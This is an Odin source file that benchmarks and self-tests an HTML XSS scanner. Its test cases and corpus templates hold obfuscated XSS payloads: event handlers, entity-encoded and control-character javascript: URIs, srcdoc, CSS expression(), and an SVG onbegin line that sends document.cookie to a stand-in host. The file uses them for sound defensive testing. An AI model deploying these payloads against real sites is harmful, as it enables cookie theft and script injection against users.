package main

fnv64 :: #force_inline proc "contextless" (h: u64, v: u64) -> u64 {
	return (h ~ v) * 1099511628211
}

splitmix64 :: proc "contextless" (state: ^u64) -> u64 {
	state^ += 0x9e3779b97f4a7c15
	z := state^
	z = (z ~ (z >> 30)) * 0xbf58476d1ce4e5b9
	z = (z ~ (z >> 27)) * 0x94d049bb133111eb
	return z ~ (z >> 31)
}

scan_str :: proc "contextless" (s: string) -> Scan_Report {
	b := transmute([]u8)s
	return scan_html_xss(b)
}

verify_kat :: proc "contextless" () -> bool {
	// 1. Unquoted attribute + event handler
	if !scan_str("<img src=x onerror=alert(1)>").blocked { return false }
	// 2. Numeric & hex HTML entity encoded javascript: URI
	if !scan_str(`<a href="&#106;&#x61;vascript:alert(1)">click</a>`).blocked { return false }
	// 3. Control-char obfuscated javascript: URI
	if !scan_str(`<a href="java&#x09;scri&#10;pt:alert(document.domain)">x</a>`).blocked { return false }
	// 4. Recursive srcdoc HTML payload
	if !scan_str(`<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>`).blocked { return false }
	// 5. CSS hex-escaped expression()
	if !scan_str(`<div style="width:expr\65 ssion(alert(1))">test</div>`).blocked { return false }
	// 6. SVG foreign namespace + onbegin
	if !scan_str(`<svg><animate onbegin=alert(1) attributeName=x></animate></svg>`).blocked { return false }
	// 7. Script-data context sink call (ignoring comments/strings)
	if !scan_str(`<script>/* comment */ var s = "safe"; eval(userInput);</script>`).blocked { return false }
	// 8. Benign HTML with safe URL and entity escaping
	if scan_str(`<p class="lead" data-note="onClick is text">1 &lt; 2 &amp; <a href="https://example.com/docs?q=javascript">docs</a></p>`).blocked { return false }
	// 9. Benign escaped code snippet
	if scan_str(`<pre><code>&lt;script&gt;alert(1)&lt;/script&gt;</code></pre>`).blocked { return false }
	// 10. Benign textarea RCDATA (tags inside textarea are NOT parsed as HTML tags)
	if scan_str(`<textarea><img src=x onerror=alert(1)></textarea>`).blocked { return false }
	return true
}

CORPUS_TEMPLATES := [8]string{
	`<div class="card"><h2 title="Article &amp; Notes">Release 2.4</h2><p>Read the <a href="https://cdn.example.org/v2/guide?ref=edge">documentation</a> for details.</p><ul><li>Item &lt;alpha&gt;</li><li>Item &quot;beta&quot;</li></ul></div>`,
	`<article><header><span class="badge">Notice</span></header><section><p>User input &lt;script&gt;alert(1)&lt;/script&gt; was escaped safely.</p><textarea name="bio">&lt;img src=x onerror=alert(1)&gt;</textarea></section></article>`,
	`<div class="banner"><a href="&#106;&#97;&#118;&#x61;&#x73;&#99;&#114;&#x69;&#112;&#116;:document.cookie">Claim</a><span style="color:#333">ok</span></div>`,
	`<svg viewBox="0 0 24 24"><path d="M0 0 L10 10"/><animate onbegin="fetch('https://evil.invalid/?c='+document.cookie)" attributeName="x"/></svg>`,
	`<form action="JaVa&#x09;ScRi&#10;Pt:alert(1)"><input type="text" value="ok"><button formaction="data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;">Go</button></form>`,
	`<div style="/* safe */ background:url(https://cdn.example/a.png); width:expr\65 ssion(alert(1))">box</div>`,
	`<iframe sandbox="allow-scripts" srcdoc="&lt;img src=x onerror=eval(name)&gt;"></iframe><meta http-equiv="ReFrEsH" content="0; url=javascript:alert(1)">`,
	`<script type="text/javascript">// benign init\nvar cfg = {"eval(": "literal", "alert(": "ignored"};\nwindow.location = cfg["eval("];\n</script>`,
}

g_buf: [2048]u8

@(export)
benchmark :: proc "c" () -> u64 {
	if !verify_kat() {
		return 0xDEAD0001
	}

	h: u64 = 14695981039346656037
	rng: u64 = 0x517CC1B727220A95

	for round := 0; round < 64; round += 1 {
		// Assemble realistic multi-section HTML request body (~1.5 KB)
		pos := 0
		for seg := 0; seg < 6; seg += 1 {
			idx := int((splitmix64(&rng) + u64(round + seg)) & 7)
			tmpl := transmute([]u8)CORPUS_TEMPLATES[idx]
			if pos + len(tmpl) + 16 < len(g_buf) {
				for k := 0; k < len(tmpl); k += 1 {
					g_buf[pos + k] = tmpl[k]
				}
				pos += len(tmpl)
				g_buf[pos] = '\n'
				pos += 1
			}
		}

		// Deterministic mutation on some rounds to test case-folding & padding
		if (round & 3) == 1 && pos > 32 {
			for k := 0; k < pos; k += 17 {
				if g_buf[k] >= 'a' && g_buf[k] <= 'z' {
					g_buf[k] -= 32
				}
			}
		}

		rep := scan_html_xss(g_buf[:pos])
		h = fnv64(h, u64(rep.risk_score))
		h = fnv64(h, u64(rep.findings_count))
		h = fnv64(h, u64(rep.tag_count))
		h = fnv64(h, u64(rep.attr_count))
		h = fnv64(h, u64(rep.entity_decoded_count))
		h = fnv64(h, rep.rule_mask)
		h = fnv64(h, rep.blocked ? 1 : 0)
	}

	return h
}
